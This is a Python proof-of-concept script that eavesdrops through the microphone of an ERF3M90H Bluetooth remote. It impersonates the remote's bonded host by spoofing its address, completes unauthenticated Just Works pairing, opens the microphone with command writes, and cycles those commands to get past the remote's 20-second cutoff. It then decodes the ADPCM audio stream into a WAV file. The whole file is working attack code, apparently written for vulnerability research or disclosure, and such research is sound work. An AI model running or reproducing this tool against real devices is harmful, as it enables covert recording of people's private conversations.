#!/usr/bin/env python3
"""Proof of concept: microphone capture from an ERF3M90H remote.

Connects to the remote presenting the address of the host it is already bonded
to, completes an unauthenticated SMP Just Works pairing, opens the microphone
and writes the audio to a WAV file.

Flow, in the order the remote requires:

  1. Connect as a central using the bonded host's address.
  2. Complete SMP pairing within 5.0 s of connecting.
  3. Let the remote lead the ATT MTU exchange and answer its request.
     It needs at least 163 to send a 160-byte audio frame.
  4. Subscribe to the audio and control characteristics.
  5. Grant the connection parameters the remote requests.
  6. Write 0C to the command characteristic to open the microphone.
  7. Read 160-byte notifications and decode them as 4-bit IMA ADPCM, high
     nibble first, with decoder state carried across the whole session.
  8. Write 0D 00 and then 0C again before each 20 s elapses.

Requires an nRF52840 dongle running pc-ble-driver connectivity firmware.
Addresses are supplied on the command line; none are compiled in.
"""


from __future__ import annotations

import argparse
import struct
import sys
import time
import wave
from queue import Empty, Queue

from pc_ble_driver_py import config

config.__conn_ic_id__ = "NRF52"

from pc_ble_driver_py.ble_driver import (  # noqa: E402
    BLEConfig,
    BLEConfigConnGatt,
    BLEDriver,
    BLEDriverObserver,
    BLEGapAddr,
    BLEGapConnParams,
    BLEGapIOCaps,
    BLEGapScanParams,
    BLEGapSecKDist,
    BLEGapSecParams,
    BLEGapSecStatus,
    BLEGattcWriteParams,
    BLEGattExecWriteFlag,
    BLEGattWriteOperation,
)

CFG_TAG = 1
TARGET = None  # set from --target

H_CMD = 0x001F
H_AUDIO = 0x0021
H_CCCD_AUDIO = 0x0022
H_CTL = 0x0024
H_CCCD_CTL = 0x0025

MIC_OPEN = bytes([0x0C])
MIC_CLOSE = bytes([0x0D, 0x00])
GET_CAPS = bytes([0x0A, 0x00, 0x04, 0x00, 0x01])

ATT_MTU = 247
MIN_MTU = 163
FRAME_LEN = 160

# The remote requests exactly these and retries three times. They are granted
# in on_gap_evt_conn_param_update_request, not used for the CONNECT_IND: the
# firmware only tests them on the update path, and dictating latency 79 at link
# setup gets the connection dropped with 0x3E before the first event.
PERIPHERAL_INTERVAL_MS = 11.25  # 9 units of 1.25 ms
PERIPHERAL_LATENCY = 79  # 0x4f
PERIPHERAL_TIMEOUT_MS = 5000  # 500 units of 10 ms

CONNECT_MIN_INTERVAL_MS = 15
CONNECT_MAX_INTERVAL_MS = 30
CONNECT_LATENCY = 0
CONNECT_TIMEOUT_MS = 6000
CONNECT_SETTLE_S = 0.2

VERBOSE = 0

GAP_ROLES = {0x01: "central", 0x02: "peripheral"}
HVX_TYPES = {0x01: "notification", 0x02: "indication"}

CTL_EVENTS = {
    0x00: "audio ended",
    0x04: "audio start",
    0x08: "assistant pressed",
    0x0A: "sync",
    0x0B: "capabilities",
}

STEP_TABLE = [
    7, 8, 9, 10, 11, 12, 13, 14, 16, 17, 19, 21, 23, 25, 28, 31, 34, 37,
    41, 45, 50, 55, 60, 66, 73, 80, 88, 97, 107, 118, 130, 143, 157, 173,
    190, 209, 230, 253, 279, 307, 337, 371, 408, 449, 494, 544, 598, 658,
    724, 796, 876, 963, 1060, 1166, 1282, 1411, 1552, 1707, 1878, 2066,
    2272, 2499, 2749, 3024, 3327, 3660, 4026, 4428, 4871, 5358, 5894,
    6484, 7132, 7845, 8630, 9493, 10442, 11487, 12635, 13899, 15289,
    16818, 18500, 20350, 22385, 24623, 27086, 29794, 32767,
]
INDEX_TABLE = [-1, -1, -1, -1, 2, 4, 6, 8]

HANDLES = {
    H_CMD: "ATVV.cmd",
    H_AUDIO: "ATVV.audio",
    H_CCCD_AUDIO: "CCCD.ATVV.audio",
    H_CTL: "ATVV.ctl",
    H_CCCD_CTL: "CCCD.ATVV.ctl",
}


def hname(handle: int) -> str:
    name = HANDLES.get(handle)
    return f"0x{handle:04x}" + (f" {name}" if name else "")


def hexdump(data: bytes, width: int = 16) -> str:
    rows = []
    for off in range(0, len(data), width):
        chunk = data[off:off + width]
        text = "".join(chr(b) if 32 <= b < 127 else "." for b in chunk)
        rows.append(f"           {off:04x}  {chunk.hex(' '):<{width * 3}} {text}")
    return "\n".join(rows)


class AdpcmDecoder:
    """IMA ADPCM, high nibble first. State persists for the whole session."""

    def __init__(self) -> None:
        self.predictor = 0
        self.index = 0

    def _nibble(self, code: int) -> int:
        step = STEP_TABLE[self.index]
        diff = step >> 3
        if code & 4:
            diff += step
        if code & 2:
            diff += step >> 1
        if code & 1:
            diff += step >> 2
        self.predictor += -diff if code & 8 else diff
        self.predictor = max(-32768, min(32767, self.predictor))
        self.index = max(0, min(88, self.index + INDEX_TABLE[code & 7]))
        return self.predictor

    def decode(self, data: bytes) -> bytes:
        out = bytearray()
        for byte in data:
            out += struct.pack("<h", self._nibble(byte >> 4))
            out += struct.pack("<h", self._nibble(byte & 0x0F))
        return bytes(out)


class Remote(BLEDriverObserver):
    def __init__(self, port: str, baud: int = 1000000,
                 att_mtu: int = ATT_MTU) -> None:
        self.port = port
        self.att_mtu = att_mtu
        self.driver = BLEDriver(serial_port=port, baud_rate=baud)
        self.driver.observer_register(self)
        self.conn_handle: int | None = None
        self.peer: BLEGapAddr | None = None
        self.events: Queue = Queue()
        self.mtu = 23
        self.frames: list[bytes] = []
        self.control: list[bytes] = []
        self.t0 = 0.0

    # -- lifecycle ---------------------------------------------------------

    def open(self) -> None:
        self.vsay(1, f"opening {self.port}")
        self.driver.open()
        cfg = BLEConfigConnGatt()
        cfg.att_mtu = self.att_mtu
        cfg.conn_cfg_tag = CFG_TAG
        self.driver.ble_cfg_set(BLEConfig.conn_gatt, cfg)
        self.driver.ble_enable()
        self.vsay(1, f"stack enabled, conn_gatt att_mtu={self.att_mtu} tag={CFG_TAG}")

    def close(self) -> None:
        if self.conn_handle is not None:
            self.vsay(1, f"disconnecting handle {self.conn_handle}")
            try:
                self.driver.ble_gap_disconnect(self.conn_handle)
                time.sleep(0.3)
            except Exception as exc:
                self.vsay(1, f"disconnect failed: {exc}")
        try:
            self.driver.close()
        except Exception as exc:
            self.vsay(1, f"driver close failed: {exc}")

    def elapsed(self) -> float:
        return time.time() - self.t0 if self.t0 else 0.0

    def say(self, msg: str) -> None:
        print(f"{self.elapsed():7.3f}s  {msg}", flush=True)

    def vsay(self, level: int, msg: str) -> None:
        if VERBOSE >= level:
            print(f"{self.elapsed():7.3f}s  | {msg}", flush=True)

    def put(self, event: str, value=None) -> None:
        self.vsay(2, f"queue += {event} {value!r}")
        self.events.put((event, value))

    # -- driver events -----------------------------------------------------

    def on_gap_evt_adv_report(self, ble_driver, conn_handle, peer_addr, rssi,
                              adv_type, adv_data):
        addr = _addr(peer_addr)
        mine = addr == TARGET
        if VERBOSE >= 2 or (VERBOSE >= 1 and mine):
            records = getattr(adv_data, "records", {}) or {}
            fields = " ".join(
                f"{k}={bytes(v).hex()}" for k, v in records.items()
            ) if VERBOSE >= 2 else ""
            self.vsay(1, f"adv {addr} type={adv_type} rssi=-{rssi}"
                         f"{' <- TARGET' if mine else ''} {fields}".rstrip())
        if self.peer is None and mine:
            self.peer = peer_addr
            self.vsay(1, f"latched peer {addr} (type={peer_addr.addr_type})")

    def on_gap_evt_connected(self, ble_driver, conn_handle, peer_addr, role,
                             conn_params):
        self.conn_handle = conn_handle
        self.vsay(1, f"CONNECT_IND handle={conn_handle} peer={_addr(peer_addr)} "
                     f"role={GAP_ROLES.get(role, role)} "
                     f"interval={conn_params.max_conn_interval_ms}ms "
                     f"latency={conn_params.slave_latency} "
                     f"timeout={conn_params.conn_sup_timeout_ms}ms")
        self.put("connected", conn_handle)

    def on_gap_evt_disconnected(self, ble_driver, conn_handle, reason):
        self.conn_handle = None
        self.say(f"disconnected by peer: {reason}")
        text = str(reason)
        if "remote_user_terminated" in text:
            self.vsay(1, "0x13: the remote terminates ~5.0 s after connect when "
                         "encryption has not completed")
        elif "failed_to_be_established" in text:
            self.vsay(1, "0x3E: the link never came up. The remote never answered "
                         "our CONNECT_IND, so nothing in the GATT flow ran")
        elif "conn_interval_unacceptable" in text:
            self.vsay(1, "0x3B: the remote rejected the connection interval")
        self.put("disconnected", reason)

    def on_gap_evt_sec_params_request(self, ble_driver, conn_handle, peer_params):
        if VERBOSE >= 1 and peer_params is not None:
            self.vsay(1, f"peer sec params bond={peer_params.bond} "
                         f"mitm={peer_params.mitm} lesc={peer_params.lesc} "
                         f"io_caps={peer_params.io_caps} "
                         f"keys={peer_params.min_key_size}-{peer_params.max_key_size}")
        self.put("sec_params_request")

    def on_gap_evt_auth_status(self, ble_driver, conn_handle, error_src, bonded,
                               sm1_levels, sm2_levels, kdist_own, kdist_peer,
                               auth_status=None):
        self.vsay(1, f"auth_status err_src={error_src} sm1={sm1_levels} "
                     f"sm2={sm2_levels} kdist_own={kdist_own} kdist_peer={kdist_peer}")
        self.put("auth_status", (bonded, auth_status))

    def on_gap_evt_conn_sec_update(self, ble_driver, conn_handle, conn_sec):
        self.vsay(1, "link encrypted; the termination timer is cancelled")
        self.put("conn_sec", conn_sec)

    def on_gap_evt_conn_param_update_request(self, ble_driver, conn_handle,
                                             conn_params):
        # Grant verbatim: the firmware tests interval == 9 and latency == 0x4f
        # before accepting them.
        self.say(
            f"conn param request {conn_params.min_conn_interval_ms}-"
            f"{conn_params.max_conn_interval_ms}ms latency="
            f"{conn_params.slave_latency} timeout={conn_params.conn_sup_timeout_ms}ms"
            " -> granting"
        )
        try:
            self.driver.ble_gap_conn_param_update(conn_handle, conn_params)
        except Exception as exc:
            self.say(f"conn param update failed: {exc}")

    def on_gap_evt_conn_param_update(self, ble_driver, conn_handle, conn_params):
        self.say(
            f"conn params now {conn_params.max_conn_interval_ms}ms "
            f"latency={conn_params.slave_latency}"
        )

    def on_gattc_evt_exchange_mtu_rsp(self, ble_driver, conn_handle, status, att_mtu):
        self.mtu = att_mtu
        self.say(f"ATT MTU = {att_mtu}")
        self.vsay(1, f"mtu_rsp status={status}; max notification payload "
                     f"{att_mtu - 3} bytes, firmware needs {FRAME_LEN}")
        self.put("mtu", att_mtu)

    def on_gatts_evt_exchange_mtu_request(self, ble_driver, conn_handle, client_mtu):
        self.say(f"peer requests MTU {client_mtu}")
        for reply in dict.fromkeys([min(client_mtu, self.att_mtu), 23]):
            try:
                self.driver.ble_gatts_exchange_mtu_reply(conn_handle, reply)
                break
            except Exception:
                continue
        else:
            self.say("could not answer the MTU request")
            return
        self.mtu = max(self.mtu, min(client_mtu, self.att_mtu))
        self.say(f"ATT MTU = {self.mtu} (peer-initiated)")
        self.put("mtu", self.mtu)

    def on_gap_evt_data_length_update_request(self, ble_driver, conn_handle,
                                              data_length_params):
        self.vsay(1, "data length update request -> accepting defaults")
        try:
            self.driver.ble_gap_data_length_update(conn_handle, None, None)
        except Exception as exc:
            self.vsay(1, f"data length update failed: {exc}")

    def on_gattc_evt_write_rsp(self, ble_driver, conn_handle, status, error_handle,
                               attr_handle, write_op, offset, data):
        self.vsay(1, f"write_rsp {hname(attr_handle)} status={status} "
                     f"op={write_op} err_handle=0x{error_handle:04x}")
        self.put("write_rsp", (attr_handle, str(status)))

    def on_gattc_evt_hvx(self, ble_driver, conn_handle, status, error_handle,
                         attr_handle, hvx_type, data):
        payload = bytes(data)
        if attr_handle == H_AUDIO:
            self.frames.append(payload)
            if len(self.frames) == 1 or len(self.frames) % 25 == 0:
                self.say(f"audio frame {len(self.frames)} ({len(payload)} bytes)")
            self.vsay(1, f"hvx {hname(attr_handle)} #{len(self.frames)} "
                         f"{len(payload)} bytes "
                         f"{HVX_TYPES.get(hvx_type, hvx_type)}")
            if VERBOSE >= 2:
                print(hexdump(payload), flush=True)
        elif attr_handle == H_CTL:
            self.control.append(payload)
            name = CTL_EVENTS.get(payload[0], "?") if payload else "?"
            self.say(f"control {payload.hex()} ({name})")
            self.vsay(1, f"hvx {hname(attr_handle)} arrives without a subscription")
        else:
            self.vsay(1, f"hvx {hname(attr_handle)} {payload.hex()}")

    # -- operations --------------------------------------------------------

    def wait(self, kind: str, timeout: float):
        self.vsay(2, f"wait for {kind} up to {timeout}s")
        deadline = time.time() + timeout
        while time.time() < deadline:
            try:
                event, value = self.events.get(timeout=0.2)
            except Empty:
                continue
            if event == kind:
                return value
            if event == "disconnected":
                return None
            self.vsay(2, f"wait({kind}) discarded {event}")
        self.vsay(1, f"wait({kind}) timed out after {timeout}s")
        return None

    def write(self, handle: int, data: bytes, timeout: float = 2.0) -> str | None:
        if self.conn_handle is None:
            return "link down"
        self.vsay(1, f"write_req {hname(handle)} <- {data.hex()} "
                     f"({len(data)} bytes)")
        params = BLEGattcWriteParams(
            write_op=BLEGattWriteOperation.write_req,
            flags=BLEGattExecWriteFlag.prepared_cancel,
            handle=handle,
            data=bytearray(data),
            offset=0,
        )
        try:
            self.driver.ble_gattc_write(self.conn_handle, params)
        except Exception as exc:
            self.vsay(1, f"ble_gattc_write raised {type(exc).__name__}: {exc}")
            return type(exc).__name__
        deadline = time.time() + timeout
        while time.time() < deadline:
            try:
                event, value = self.events.get(timeout=0.2)
            except Empty:
                continue
            if event == "write_rsp" and value[0] == handle:
                return None if "success" in value[1].lower() else value[1]
            if event == "disconnected":
                return "disconnected"
            self.vsay(2, f"write({hname(handle)}) discarded {event}")
        return "timeout"

    def connect(self, timeout: float, spoof: str | None) -> bool:
        if spoof:
            octets = [int(x, 16) for x in spoof.split(":")]
            self.driver.ble_gap_addr_set(BLEGapAddr(BLEGapAddr.Types.public, octets))
            self.vsay(1, f"own address set to {spoof} (public)")
        self.vsay(1, f"scanning for {TARGET}, interval 100ms window 100ms, "
                     f"up to {timeout:.0f}s")
        self.driver.ble_gap_scan_start(
            scan_params=BLEGapScanParams(interval_ms=100, window_ms=100,
                                         timeout_s=int(timeout))
        )
        deadline = time.time() + timeout
        while time.time() < deadline and self.peer is None:
            time.sleep(0.05)
        try:
            self.driver.ble_gap_scan_stop()
        except Exception:
            pass
        if self.peer is None:
            return False
        time.sleep(CONNECT_SETTLE_S)
        self.vsay(1, f"connecting: interval {CONNECT_MIN_INTERVAL_MS}-"
                     f"{CONNECT_MAX_INTERVAL_MS}ms latency {CONNECT_LATENCY} "
                     f"timeout {CONNECT_TIMEOUT_MS}ms tag={CFG_TAG}")
        self.driver.ble_gap_connect(
            address=self.peer,
            scan_params=BLEGapScanParams(interval_ms=100, window_ms=100, timeout_s=10),
            conn_params=BLEGapConnParams(
                min_conn_interval_ms=CONNECT_MIN_INTERVAL_MS,
                max_conn_interval_ms=CONNECT_MAX_INTERVAL_MS,
                conn_sup_timeout_ms=CONNECT_TIMEOUT_MS,
                slave_latency=CONNECT_LATENCY,
            ),
            tag=CFG_TAG,
        )
        if self.wait("connected", 15) is None:
            return False
        self.t0 = time.time()
        self.say("connected; 5.0 s to encrypt")
        return True

    def encrypt(self, timeout: float = 6.0) -> bool:
        dist = BLEGapSecKDist(enc=True, id=True, sign=False, link=False)
        params = BLEGapSecParams(
            bond=True, mitm=False, lesc=False, keypress=False,
            io_caps=BLEGapIOCaps.none, oob=False,
            min_key_size=7, max_key_size=16,
            kdist_own=dist, kdist_peer=dist,
        )
        self.vsay(1, "SMP pairing_req: bond=1 mitm=0 lesc=0 io_caps=none "
                     "(Just Works), keys 7-16")
        self.driver.ble_gap_authenticate(self.conn_handle, params)
        deadline = time.time() + timeout
        replied = False
        while time.time() < deadline:
            try:
                event, value = self.events.get(timeout=0.2)
            except Empty:
                continue
            if event == "sec_params_request" and not replied:
                replied = True
                self.vsay(1, "sec_params_reply(success, sec_params=None) as central")
                # As central, sec_params must be None here.
                self.driver.ble_gap_sec_params_reply(
                    self.conn_handle, BLEGapSecStatus.success,
                    sec_params=None, keyset=None,
                )
            elif event == "conn_sec":
                self.say(f"encrypted: {value}")
            elif event == "auth_status":
                bonded, status = value
                self.say(f"auth_status bonded={bonded} status={status}")
                return bool(bonded)
            elif event == "disconnected":
                return False
            else:
                self.vsay(2, f"encrypt() discarded {event}")
        self.vsay(1, f"no auth_status within {timeout}s")
        return False


def _addr(gap_addr: BLEGapAddr) -> str:
    return ":".join(f"{b:02X}" for b in gap_addr.addr)


def write_wav(path: str, pcm: bytes, rate: int) -> None:
    with wave.open(path, "wb") as fh:
        fh.setnchannels(1)
        fh.setsampwidth(2)
        fh.setframerate(rate)
        fh.writeframes(pcm)


def main() -> int:
    ap = argparse.ArgumentParser(description=__doc__,
                                 formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--port", default="<SERIAL_PORT>")
    ap.add_argument("--target", required=True,
                    help="remote's Bluetooth address")
    ap.add_argument("--as", dest="spoof", required=True,
                    help="bonded host address to present")
    ap.add_argument("--scan-timeout", type=float, default=120)
    ap.add_argument("--listen", type=float, default=15,
                    help="total capture seconds")
    ap.add_argument("--cycle", type=float, default=17,
                    help="seconds between MIC_CLOSE/MIC_OPEN restarts; must stay "
                         "under 20 or the remote ignores every later open")
    ap.add_argument("--rate", type=int, default=16000)
    ap.add_argument("--wav", default="dump/voice.wav")
    ap.add_argument("--raw", help="also write the undecoded ADPCM stream here")
    ap.add_argument("-v", "--verbose", action="count", default=0,
                    help="-v logs every GAP/GATT event; -vv adds payload "
                         "hexdumps and queue traffic")
    args = ap.parse_args()

    global VERBOSE
    VERBOSE = args.verbose

    global TARGET
    TARGET = args.target.upper()

    remote = Remote(args.port)
    remote.open()
    try:
        if not remote.connect(args.scan_timeout, args.spoof):
            print("remote never advertised")
            return 1

        if not remote.encrypt():
            print("encryption failed; the remote will terminate at 5.0 s")
            return 1

        # Let the remote lead the ATT MTU exchange. It requests one shortly
        # after pairing and gates its own transmit path on the outcome, so
        # initiating one here instead leaves it unable to send audio frames.
        remote.vsay(1, "waiting for the remote's MTU request")
        if remote.wait("mtu", 5) is None:
            remote.say("the remote never requested an MTU")
        if remote.mtu < MIN_MTU:
            remote.say(f"MTU {remote.mtu} < {MIN_MTU}: {FRAME_LEN}-byte frames "
                       "cannot be sent; continuing for control events")

        remote.vsay(1, "step 4: subscribe to audio and control")
        for handle, name in ((H_CCCD_CTL, "control"), (H_CCCD_AUDIO, "audio")):
            err = remote.write(handle, b"\x01\x00")
            remote.say(f"CCCD 0x{handle:04x} ({name}): {err or 'enabled'}")

        remote.vsay(1, "step 5: GET_CAPS")
        remote.write(H_CMD, GET_CAPS)
        time.sleep(0.3)

        remote.vsay(1, "step 6: MIC_OPEN")
        err = remote.write(H_CMD, MIC_OPEN)
        remote.say(f"MIC_OPEN: {err or 'accepted'}")

        remote.vsay(1, f"step 7: listening {args.listen:.1f}s, "
                       f"restarting every {args.cycle:.1f}s")
        deadline = time.time() + args.listen
        next_tick = time.time() + 1.0
        next_cycle = time.time() + args.cycle
        while time.time() < deadline and remote.conn_handle is not None:
            time.sleep(0.1)
            now = time.time()
            if now >= next_cycle and deadline - now > 1.0:
                next_cycle = now + args.cycle
                remote.say(f"cycle at {len(remote.frames)} frames: "
                           f"{remote.write(H_CMD, MIC_CLOSE) or 'closed'}, "
                           f"{remote.write(H_CMD, MIC_OPEN) or 'reopened'}")
            if VERBOSE >= 1 and now >= next_tick:
                next_tick += 1.0
                remote.vsay(1, f"tick: {len(remote.frames)} audio frames, "
                               f"{len(remote.control)} control events, "
                               f"{deadline - now:.1f}s left")

        if remote.conn_handle is not None:
            remote.vsay(1, "step 8: MIC_CLOSE")
            remote.say(f"MIC_CLOSE: {remote.write(H_CMD, MIC_CLOSE) or 'accepted'}")
    finally:
        remote.close()

    stream = b"".join(remote.frames)
    print(f"\n{len(remote.frames)} frames, {len(stream)} bytes, "
          f"{len(remote.control)} control events")
    if not remote.frames:
        return 1

    sizes = sorted({len(f) for f in remote.frames})
    if sizes != [FRAME_LEN]:
        print(f"unexpected frame sizes: {sizes}")

    if args.raw:
        with open(args.raw, "wb") as fh:
            fh.write(stream)
        print(f"raw ADPCM -> {args.raw}")

    decoder = AdpcmDecoder()
    pcm = decoder.decode(stream)
    if VERBOSE >= 1:
        peak = max(abs(v) for v in struct.unpack(f"<{len(pcm) // 2}h", pcm)) if pcm else 0
        print(f"decoder end state predictor={decoder.predictor} "
              f"index={decoder.index} peak={peak}")
    write_wav(args.wav, pcm, args.rate)
    print(f"{len(pcm) // 2} samples ({len(pcm) / 2 / args.rate:.2f}s) -> {args.wav}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
